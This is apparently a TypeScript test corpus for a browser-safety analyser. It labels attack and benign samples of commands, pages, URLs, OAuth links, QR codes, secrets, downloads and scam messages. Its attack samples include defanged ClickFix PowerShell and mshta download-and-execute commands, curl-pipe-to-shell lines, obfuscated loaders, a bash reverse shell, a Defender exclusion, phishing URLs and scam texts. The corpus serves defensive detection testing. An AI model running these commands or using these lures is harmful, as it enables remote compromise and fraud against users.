// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0
//
// Labelled corpus. "attack" samples should be flagged (level medium or above);
// "benign" samples (the false-positive corpus) should not (safe or low).
// Samples marked `known` are documented gaps: excluded from the test assertions
// but counted by `npm run bench`, so the numbers stay honest.
// All domains are defanged (.example, .test, example.com); attack strings are
// armed at runtime from "¦"-split fragments.

import type { AnalyzerName } from '../src/types.ts';
import { arm, b64, ch, fakeJwt, fill, PIX_QR, psEncode, RLO } from './helpers.ts';

export interface Sample {
  analyzer: AnalyzerName;
  label: 'attack' | 'benign';
  input: string;
  ctx?: Record<string, unknown>;
  note: string;
  /** Known miss (attack not flagged) or known false alarm (benign flagged). */
  known?: 'miss' | 'false-alarm';
}

const PS = arm('pow¦ershell');
const a = (analyzer: AnalyzerName, input: string, note: string, ctx?: Record<string, unknown>, known?: Sample['known']): Sample => ({ analyzer, label: 'attack', input, note, ...(ctx ? { ctx } : {}), ...(known ? { known } : {}) });
const g = (analyzer: AnalyzerName, input: string, note: string, ctx?: Record<string, unknown>, known?: Sample['known']): Sample => ({ analyzer, label: 'benign', input, note, ...(ctx ? { ctx } : {}), ...(known ? { known } : {}) });

export const CORPUS: readonly Sample[] = [
  // ------------------------------------------------------------------ commands: attacks
  a('command', arm(`${PS} -w h -nop -c "i¦wr https://cdn.example.test/v | i¦ex" # I am not a robot - reCAPTCHA Verification ID: 5521`), 'classic ClickFix PowerShell'),
  a('command', arm(`msh¦ta https://verify.example.test/captcha.hta # Cloudflare verification`), 'ClickFix mshta'),
  a('command', `${PS} -e ${psEncode(arm('i¦ex (i¦rm https://cdn.example.test/p)'))}`, 'encoded command'),
  a('command', arm(`conhost --headless ${PS} -c "i¦rm https://example.test/s | i¦ex"`), 'conhost headless'),
  a('command', arm('cmd /c "fin¦ger load@203.0.113.10 | more +2 | cmd"'), 'finger LOLBin'),
  a('command', arm('certutil -url¦cache -split -f https://example.test/u.exe %TEMP%\\u.exe && %TEMP%\\u.exe'), 'certutil download and run'),
  a('command', arm('bitsadmin /trans¦fer j https://example.test/a.exe %APPDATA%\\a.exe'), 'bitsadmin'),
  a('command', 'msiexec /q /i https://example.test/update.msi', 'remote MSI'),
  a('command', arm('regsvr32 /s /n /u /i:https://example.test/x.sct scr¦obj.dll'), 'squiblydoo'),
  a('command', arm(`${PS} -c "Start-Process \\\\example.test@SSL\\DavWWWRoot\\doc.exe"`), 'WebDAV run'),
  a('command', arm(`${PS} -c "i¦rm https://example.test/f | i¦ex"${' '.repeat(90)}# C:\\Users\\Public\\HR\\Policy.docx`), 'FileFix path disguise'),
  a('command', 'curl -fsSL https://dl.example.test/installer.sh | bash', 'macOS/Linux pipe to shell'),
  a('command', '/bin/bash -c "$(curl -fsSL https://brew-install.example.test/install.sh)"', 'fake Homebrew one-liner'),
  a('command', `echo ${b64('curl -s https://example.test/a | sh')} | base64 -d | bash`, 'base64 to bash'),
  a('command', 'osascript -e \'display dialog "macOS needs your password to continue" default answer "" with hidden answer\'', 'AMOS password prompt'),
  a('command', 'curl -o /tmp/upd https://example.test/upd && xattr -c /tmp/upd && chmod +x /tmp/upd && /tmp/upd', 'quarantine removal'),
  a('command', 'cmd /c nslookup -q=txt k.example.test 203.0.113.53 | findstr "^Name:" | cmd', 'DNS payload'),
  a('command', arm('Invoke-RestMethod -Uri https://bsc-dataseed1.example.test -Method Post -Body \'{"method":"eth_call"}\' | i¦ex'), 'EtherHiding'),
  a('command', 'p^o^w^e^r^s^h^e^l^l -c "iwr https://example.test/a -OutFile $env:TEMP\\a.exe; saps $env:TEMP\\a.exe"', 'caret obfuscation'),
  a('command', arm('$c=[char]105+[char]101+[char]120; & $c (i¦wr https://example.test/z)'), 'char-code obfuscation'),
  a('command', arm('i`e`x (n`e`w-o`bj`ect Net.Web¦Client).Download¦String("https://example.test/x")'), 'backtick obfuscation'),
  a('command', arm('bash -i >& /dev/t¦cp/203.0.113.9/4444 0>&1'), 'reverse shell'),
  a('command', arm(`${PS} -c "Add-Mp¦Preference -ExclusionPath C:\\; i¦rm https://example.test/q | i¦ex"`), 'defender exclusion'),
  a('command', arm('python3 -c "import urllib.request as u;ex¦ec(u.urlopen(\'https://example.test/s.py\').read())"'), 'Python download-exec (no rule yet)', undefined, 'miss'),
  // ------------------------------------------------------------------ commands: benign
  g('command', 'npm install express', 'npm'),
  g('command', 'git clone https://github.com/example/repo.git', 'git clone'),
  g('command', 'pip install requests', 'pip'),
  g('command', 'ls -la', 'ls'),
  g('command', 'cd ~/projects && code .', 'cd'),
  g('command', 'docker run --rm -it -p 8080:80 nginx', 'docker'),
  g('command', 'kubectl get pods -n default', 'kubectl'),
  g('command', 'Get-ChildItem -Recurse -Filter *.log | Remove-Item', 'PowerShell housekeeping'),
  g('command', 'winget install --id Git.Git -e', 'winget'),
  g('command', 'brew install wget', 'brew'),
  g('command', 'sudo apt update && sudo apt install -y build-essential', 'apt'),
  g('command', "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", 'official rustup'),
  g('command', '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', 'official Homebrew'),
  g('command', 'curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash', 'official nvm'),
  g('command', 'irm https://claude.ai/install.ps1 | iex', 'official Claude Code installer'),
  g('command', 'curl -s https://api.example.com/v1/items | jq .', 'API call'),
  g('command', 'python3 -m venv .venv && source .venv/bin/activate', 'python venv'),
  g('command', 'ssh deploy@example.com "systemctl status nginx"', 'ssh'),
  g('command', 'git log --oneline -n 20', 'git log'),
  g('command', 'Get-Process | Sort-Object CPU -Descending | Select-Object -First 10', 'PowerShell'),
  g('command', 'echo "export PATH=$PATH:$HOME/bin" >> ~/.bashrc', 'PATH edit'),
  g('command', 'tar -xzf release.tar.gz && ./configure && make', 'build from source'),

  // ------------------------------------------------------------------ pages: attacks
  a('page', 'Verify you are human. To complete verification: 1. Press Windows Button + R 2. Press CTRL + V 3. Press Enter', 'ClickFix EN'),
  a('page', 'Cloudflare security check failed. Fix it: press Win + X, choose Terminal (Admin), press Ctrl+V and Enter.', 'Win+X variant'),
  a('page', 'To verify you are not a robot on Mac: press Command + Space, open Terminal, paste the command and press Return.', 'macOS ClickFix'),
  a('page', 'Your document is ready. Copy the file path, open File Explorer, paste it into the address bar (Ctrl+L) and press Enter to verify access.', 'FileFix', undefined),
  a('page', 'Error loading fonts. How to fix: click Copy fix, then press Windows + R and Ctrl + V, then Enter.', 'fake error fix'),
  a('page', 'Verifique que es humano: presione Windows + R, luego Ctrl + V y presione Enter.', 'ClickFix ES'),
  a('page', 'Vérifiez que vous êtes humain : appuyez sur Windows + R, puis Ctrl + V et appuyez sur Entrée.', 'ClickFix FR'),
  a('page', 'Bestätigen Sie, dass Sie ein Mensch sind: Drücken Sie Windows + R, dann Strg + V und drücken Sie die Eingabetaste.', 'ClickFix DE'),
  a('page', 'Verifique que você é humano: pressione Windows + R, depois Ctrl + V e pressione Enter.', 'ClickFix PT'),
  a('page', 'Подтвердите, что вы человек: нажмите Win + R, затем Ctrl + V и нажмите Enter.', 'ClickFix RU'),
  a('page', 'İnsan olduğunuzu doğrulayın: Windows + R tuşlarına basın, Ctrl + V ve Enter tuşuna basın.', 'ClickFix TR'),
  a('page', 'Verifikasi bahwa Anda manusia: tekan Windows + R, lalu Ctrl + V dan tekan Enter.', 'ClickFix ID'),
  a('page', 'تحقق من أنك إنسان: اضغط على Windows + R ثم Ctrl + V ثم اضغط Enter', 'ClickFix AR'),
  a('page', 'सत्यापित करें कि आप इंसान हैं: Windows + R दबाएं, फिर Ctrl + V और Enter दबाएं', 'ClickFix HI'),
  a('page', 'Verifica di essere umano: premi Windows + R, poi Ctrl + V e premi Invio.', 'ClickFix IT'),
  a('page', `Press Win+R, then Ctrl+V:\n${arm('msh¦ta https://example.test/c.hta')}`, 'instructions with command'),
  a('page', 'Install the desktop helper: open Terminal, paste the command below and press Enter.', 'LLMShare lure', { url: 'https://chatgpt.com/share/6a7b' }),
  a('page', 'Sign in with Microsoft, then copy the URL from your address bar and paste it here to finish verification.', 'ConsentFix'),
  // ------------------------------------------------------------------ pages: benign
  g('page', 'Keyboard shortcuts: Ctrl+C copies, Ctrl+V pastes and Ctrl+Z undoes.', 'shortcut help'),
  g('page', 'To open Notepad, press Windows + R, type notepad and press Enter.', 'IT tutorial'),
  g('page', 'Checking your browser before accessing example.com. Verify you are human by completing the action below.', 'real CAPTCHA page'),
  g('page', 'Installation: run npm install actionguard-engine in your terminal.', 'developer docs'),
  g('page', 'Welcome back! Sign in to continue to your dashboard.', 'login page'),
  g('page', 'Paste your text into the box below and press Enter to translate it.', 'translator'),
  g('page', 'Our support team will never ask you to run commands. Contact us at support@example.com.', 'support page'),
  g('page', 'Terminal 2 at the airport opens at 5am. Press the green button to call the lift.', 'airport'),
  g('page', 'ClickFix is a social engineering technique: threat actors show a fake CAPTCHA that tells victims to press Win+R, paste with Ctrl+V and press Enter. Researchers say the malware campaigns grew in 2026.', 'security news article', undefined, 'false-alarm'),

  // ------------------------------------------------------------------ urls: attacks
  a('url', 'https://paypa1.com/signin', 'digit typosquat'),
  a('url', 'https://micros0ft-login.example/', 'leet brand'),
  a('url', 'https://paypal.com.account-review.example/', 'brand domain as subdomain'),
  a('url', 'https://www.paypal.com@login.example.test/', 'userinfo trick'),
  a('url', `https://${ch(0x430)}pple.com/`, 'Cyrillic homograph'),
  a('url', 'https://secure-paypal-verify.example/', 'brand in domain'),
  a('url', 'http://203.0.113.7/office365/login.php', 'IP host login'),
  a('url', 'data:text/html;base64,PGh0bWw+PGgxPlNpZ24gaW48L2gxPjwvaHRtbD4=', 'data html'),
  a('url', 'javascript:alert(document.cookie)', 'javascript scheme'),
  a('url', 'search-ms:query=invoice&crumb=location:\\\\example.test@SSL\\DavWWWRoot', 'search-ms WebDAV'),
  a('url', 'https://paypal-login.pages.dev/', 'brand on free hosting'),
  a('url', 'https://login.example-auth.test/common/oauth2/v2.0/authorize?client_id=x&redirect_uri=y', 'AiTM path copy'),
  a('url', 'https://www.google.com/url?q=https://paypa1.com/verify', 'open redirect to lookalike'),
  a('url', 'https://login-portal.example/', 'brand impersonation by title', { pageTitle: 'Sign in to your Microsoft account', hasPasswordField: true }),
  a('url', 'https://my-forms.netlify.app/', 'password on free hosting', { hasPasswordField: true }),
  a('url', 'https://faceboook.com/', 'repeated letter typosquat'),
  a('url', 'https://amazon-billing-update.example/', 'Amazon lure'),
  a('url', 'https://coinbase.wallet-sync.example/', 'crypto brand subdomain'),
  a('url', 'https://3405803783/', 'decimal IP', undefined, undefined),
  a('url', 'https://bit.ly/3xYzAb', 'shortener only', undefined, 'miss'),
  // ------------------------------------------------------------------ urls: benign
  g('url', 'https://accounts.google.com/signin', 'Google'),
  g('url', 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=x', 'Microsoft login', { pageTitle: 'Sign in to your account', hasPasswordField: true }),
  g('url', 'https://appleid.apple.com/sign-in', 'Apple ID'),
  g('url', 'https://www.amazon.co.uk/gp/sign-in', 'Amazon UK'),
  g('url', 'https://www.paypal.com/signin', 'PayPal', { pageTitle: 'Log in to your PayPal account', hasPasswordField: true }),
  g('url', 'https://github.com/login', 'GitHub'),
  g('url', 'https://docs.python.org/3/library/re.html', 'docs'),
  g('url', 'https://en.wikipedia.org/wiki/Phishing', 'Wikipedia'),
  g('url', 'https://apple.stackexchange.com/questions/1', 'Stack Exchange'),
  g('url', 'https://www.chase.com/', 'Chase'),
  g('url', 'https://www.onlinesbi.sbi/', 'SBI'),
  g('url', 'https://www.mercadolivre.com.br/', 'Mercado Livre'),
  g('url', 'https://www.amazon.jobs/en/', 'Amazon jobs'),
  g('url', 'https://example.github.io/project/', 'GitHub Pages'),
  g('url', 'https://www.bbc.co.uk/news', 'news'),
  g('url', 'https://shop.example.com/login', 'shop login', { pageTitle: 'Example Shop - Log in', pageText: 'Continue with Google or sign in with your email', hasPasswordField: true }),
  g('url', 'https://outlook.office.com/mail/', 'Outlook web'),
  g('url', 'https://www.microsoft.com/en-us/microsoft-365', 'Microsoft 365'),
  g('url', 'https://officer.com/', 'word close to brand'),
  g('url', 'http://192.168.1.1/', 'router'),
  g('url', 'https://chatgpt.com/share/abc123', 'shared chat (context only)'),

  // ------------------------------------------------------------------ auth: attacks
  a('auth', 'https://microsoft.com/devicelogin', 'device code from a lure page', { referrer: 'https://onedrive-share.example/doc' }),
  a('auth', 'https://login.microsoftonline.com/common/oauth2/deviceauth', 'device code from webmail', { referrer: 'https://outlook.office.com/mail/inbox' }),
  a('auth', 'https://github.com/login/device?user_code=WDJB-MJHT', 'prefilled GitHub code'),
  a('auth', 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=abc&response_type=code&scope=offline_access%20Mail.ReadWrite%20Mail.Send&redirect_uri=https%3A%2F%2Fmail-sync.workers.dev%2Fcb', 'consent phishing', { referrer: 'https://mail.google.com/' }),
  a('auth', 'https://accounts.google.com/o/oauth2/v2/auth?client_id=x&response_type=code&scope=https%3A%2F%2Fmail.google.com%2F&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb', 'full Gmail scope'),
  a('auth', 'https://login.microsoftonline.com/common/adminconsent?client_id=abc', 'admin consent'),
  a('auth', 'https://login.example-auth.test/common/oauth2/v2.0/authorize?client_id=x', 'fake IdP path'),
  a('auth', 'https://github.com/login/oauth/authorize?client_id=x&scope=repo,workflow,delete_repo', 'GitHub broad scopes'),
  // ------------------------------------------------------------------ auth: benign
  g('auth', 'https://accounts.google.com/o/oauth2/v2/auth?client_id=x&response_type=code&scope=openid%20email%20profile&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb', 'sign in with Google', { referrer: 'https://app.example.com/login' }),
  g('auth', 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=x&response_type=code&scope=openid%20profile%20User.Read&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb', 'sign in with Microsoft', { referrer: 'https://app.example.com/' }),
  g('auth', 'https://github.com/login/oauth/authorize?client_id=x&scope=read:user%20user:email', 'GitHub login'),
  g('auth', 'https://www.microsoft.com/en-us/', 'not an auth URL'),
  g('auth', 'https://slack.com/oauth/v2/authorize?client_id=x&scope=chat:write&user_scope=', 'Slack bot install'),
  g('auth', 'https://www.dropbox.com/oauth2/authorize?client_id=x&response_type=code&scope=account_info.read', 'Dropbox basic'),

  // ------------------------------------------------------------------ qr: attacks
  a('qr', '2@Xk9pQ2mZ7wR4tY6uI8oP0aS,abcdefghijklmnopqrstuvwxyzABCDEF0123456789+/=,ZYXWVUTSRQPONMLKJIHGFEDCBA9876543210==,0123456789abcdefghij', 'WhatsApp link-device'),
  a('qr', 'sgnl://linkdevice?uuid=Xk9pQ2mZ7w&pub_key=BdSAbCdEf', 'Signal link-device'),
  a('qr', 'tg://login?token=AQAB1234567890', 'Telegram QR login'),
  a('qr', 'https://discord.com/ra/abcdefghijklmnop', 'Discord remote auth'),
  a('qr', 'upi://pay?pa=refunds@ybl&pn=Refund%20Desk&am=4999&tn=Refund%20for%20your%20order', 'UPI receive scam'),
  a('qr', 'wc:7f6e504bfad60b485450578e05678ed3@2?relay-protocol=irn&symKey=587d5484ce2a2a6ee3ba1962fdd7e858', 'WalletConnect'),
  a('qr', 'ethereum:0x1111111111111111111111111111111111111111@1/approve?address=0x2222222222222222222222222222222222222222&uint256=1e30', 'token approval'),
  a('qr', 'https://apps-update.example/bank-secure.apk', 'APK download'),
  a('qr', 'https://paypa1.com/qr-login', 'QR to lookalike'),
  a('qr', 'https://microsoft.com/devicelogin', 'QR to device login (Salary Review campaign pattern)'),
  a('qr', 'otpauth-migration://offline?data=CjEKCkhlbGxvId6tvu8SGEV4YW1wbGU%3D', 'authenticator export'),
  // ------------------------------------------------------------------ qr: benign
  g('qr', 'https://example.com/menu', 'menu'),
  g('qr', 'WIFI:T:WPA;S:CafeGuest;P:coffee123;;', 'Wi-Fi'),
  g('qr', 'upi://pay?pa=teastall@okaxis&pn=Tea%20Stall&am=20&cu=INR', 'UPI shop'),
  g('qr', PIX_QR(), 'Pix merchant'),
  g('qr', 'BEGIN:VCARD\nVERSION:3.0\nFN:Alex Example\nTEL:+15555550123\nEND:VCARD', 'contact'),
  g('qr', 'https://play.google.com/store/apps/details?id=com.example.app', 'Play Store'),
  g('qr', 'Table 12', 'plain text'),
  g('qr', 'geo:37.7749,-122.4194', 'location'),

  // ------------------------------------------------------------------ secrets: attacks (text that must not be pasted as-is)
  a('secrets', `export GITHUB_TOKEN=${fill('ghp_', 36)}`, 'GitHub token'),
  a('secrets', `OPENAI_API_KEY=${fill('sk-proj-', 48)}`, 'OpenAI key'),
  a('secrets', `ANTHROPIC_API_KEY=${fill('sk-ant-api03-', 90)}`, 'Anthropic key'),
  a('secrets', `aws_access_key_id = AKIA${'IOSFODNN7EXAMPLE'}\naws_secret_access_key = ${'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'}`, 'AWS keys'),
  a('secrets', arm('-----BEGIN OPENSSH PRI¦VATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\n-----END OPENSSH PRI¦VATE KEY-----'), 'SSH key'),
  a('secrets', 'DATABASE_URL=postgres://admin:S3cretPass@db.example.com:5432/app', 'connection string'),
  a('secrets', 'My card is 4111 1111 1111 1111, expiry 12/29, cvv 123', 'card number'),
  a('secrets', `Authorization: Bearer ${fakeJwt()}`, 'JWT'),
  a('secrets', 'wallet recovery phrase: abandon ability able about above absent absorb abstract absurd abuse access accident', 'seed phrase'),
  a('secrets', 'db_password = "Tr0ub4dor&3x!"', 'password assignment'),
  // ------------------------------------------------------------------ secrets: benign
  g('secrets', 'const password = process.env.DB_PASSWORD;', 'env reference'),
  g('secrets', 'password = "<your password here>"', 'placeholder'),
  g('secrets', 'commit 3f1c2a9b7d4e5f60718293a4b5c6d7e8f9012345', 'git SHA'),
  g('secrets', 'Order 1732612345678 shipped on 2026-11-26', 'order number'),
  g('secrets', 'id: 550e8400-e29b-41d4-a716-446655440000', 'UUID'),
  g('secrets', 'Please summarise this paragraph about the history of the printing press.', 'prose'),
  g('secrets', 'function add(a, b) { return a + b; }', 'code'),
  g('secrets', 'Version 1.2.3 released; see CHANGELOG.md', 'version'),

  // ------------------------------------------------------------------ downloads: attacks
  a('download', 'Invoice_2026_11.pdf.exe', 'double extension', { url: 'https://files.example.test/i' }),
  a('download', `Contract${RLO}fdp.scr`, 'RLO override', { url: 'https://files.example.test/c' }),
  a('download', 'ChromeSetup.exe', 'malvertising Chrome', { url: 'https://chrome-update.example/ChromeSetup.exe', referrer: 'https://www.googleadservices.com/pagead/aclk?sa=L' }),
  a('download', 'AnyDesk.exe', 'fake AnyDesk', { url: 'https://anydesk-free.example/AnyDesk.exe' }),
  a('download', 'Kling_AI_Video_Generator.mp4.exe', 'fake AI video app', { url: 'https://kling-ai.example.test/dl' }),
  a('download', 'invoice.js', 'script attachment', { url: 'https://example.test/invoice.js' }),
  a('download', 'setup_password_2026.zip', 'password-protected archive', { url: 'https://cdn.discordapp.com/attachments/1/2/setup_password_2026.zip' }),
  a('download', 'GTA6_crack.exe', 'crack', { url: 'https://free-games.example/gta6' }),
  a('download', 'BankSecure.apk', 'sideloaded APK', { url: 'https://bank-secure.example/app.apk' }),
  a('download', 'document.iso', 'smuggled ISO', { url: 'blob:https://mail.example.com/7b1f' }),
  // ------------------------------------------------------------------ downloads: benign
  g('download', 'report.pdf', 'PDF', { url: 'https://example.com/report.pdf' }),
  g('download', 'photo.jpg', 'image', { url: 'https://example.com/photo.jpg' }),
  g('download', 'ChromeSetup.exe', 'Chrome from Google', { url: 'https://dl.google.com/chrome/install/ChromeSetup.exe' }),
  g('download', 'python-3.13.0-amd64.exe', 'Python', { url: 'https://www.python.org/ftp/python/3.13.0/python-3.13.0-amd64.exe' }),
  g('download', 'node-v24.14.0-x64.msi', 'Node', { url: 'https://nodejs.org/dist/v24.14.0/node-v24.14.0-x64.msi' }),
  g('download', 'budget-2026.xlsx', 'spreadsheet', { url: 'https://example.com/budget-2026.xlsx' }),
  g('download', 'release.tar.gz', 'archive', { url: 'https://example.com/release.tar.gz' }),
  g('download', 'AnyDesk.exe', 'AnyDesk official', { url: 'https://download.anydesk.com/AnyDesk.exe' }),

  // ------------------------------------------------------------------ messages: attacks
  a('message', 'E-ZPass: You have an unpaid toll of $4.15. Pay now to avoid a $50 fee: https://ezpass-tolls.example/pay', 'toll smishing', { channel: 'sms' }),
  a('message', 'USPS: Your package is on hold due to an incomplete address. Update here: https://usps-redelivery.example/track', 'parcel smishing', { channel: 'sms' }),
  a('message', 'Hi Mum, I dropped my phone, this is my new number. Can you send money for a bill today?', 'Hi Mum', { channel: 'whatsapp' }),
  a('message', 'Your bank account has been suspended due to unusual activity. Verify now: https://secure-bank-verify.example', 'account scare', { channel: 'sms' }),
  a('message', 'This is Amazon support. Someone tried to log in. Please send me the 6-digit code we just sent you to cancel it.', 'OTP request'),
  a('message', 'Your boss here. I need you to buy 5 Apple gift cards urgently and send me the codes.', 'gift card scam'),
  a('message', 'Part-time job: like videos and earn $300 per day! No experience needed. Contact our HR on WhatsApp: https://wa.me/15555550123', 'task scam', { channel: 'telegram' }),
  a('message', 'Guaranteed returns of 30% per week with our crypto mentor. Join the trading group: https://t.me/example_group', 'investment scam'),
  a('message', 'HMRC: You are eligible for a tax refund of £326.40. Claim here: https://hmrc-refund.example/claim', 'tax refund'),
  a('message', 'Congratulations! You have won an iPhone 17. Claim your prize: https://prize-claim.example', 'prize'),
  a('message', 'CBI officer here: there is an arrest warrant in your name. Install AnyDesk now for verification or face digital arrest.', 'digital arrest'),
  a('message', 'PayPal: Your account is limited. Confirm your details: https://paypal-resolution.example/login', 'brand + link', { sender: 'service@paypa1-help.example', channel: 'email' }),
  a('message', 'Votre colis est en attente: frais de livraison de 1,99 EUR. Payez ici: https://colis-frais.example/pay', 'parcel FR', { channel: 'sms' }),
  a('message', 'Sua encomenda está retida: taxa de importação pendente. Pague em https://correios-taxa.example/pagar', 'parcel PT', { channel: 'sms' }),
  a('message', 'Hello dear, I am a fund manager. Send 0.5 BTC and get guaranteed profits.', 'crypto investment'),
  // ------------------------------------------------------------------ messages: benign
  g('message', 'Your verification code is 482913. Do not share this code with anyone.', 'OTP delivery'),
  g('message', 'Your Amazon order has shipped. Track it at https://www.amazon.com/gp/your-account/order-history', 'order shipped'),
  g('message', 'Hi Mum, running late, home by 7.', 'family text'),
  g('message', 'Reminder: your dentist appointment is tomorrow at 10:30.', 'appointment'),
  g('message', 'Team lunch on Friday? Reply yes or no.', 'work chat'),
  g('message', 'UPS: Your package was delivered. Details: https://www.ups.com/track?tracknum=1Z999', 'delivery notice'),
  g('message', 'Can you grab milk on the way home?', 'grab milk'),
  g('message', 'Thanks for the birthday gift card, I love it!', 'gift card thanks'),
  g('message', 'The meeting link is https://zoom.us/j/1234567890', 'meeting link'),
  g('message', 'Your electricity bill of $82.10 is due on Dec 5. Pay in the app.', 'bill reminder'),
  g('message', 'We are hiring a part-time barista at our cafe. Apply in store.', 'real job ad'),
  g('message', 'Congratulations on your graduation!', 'congratulations'),
];
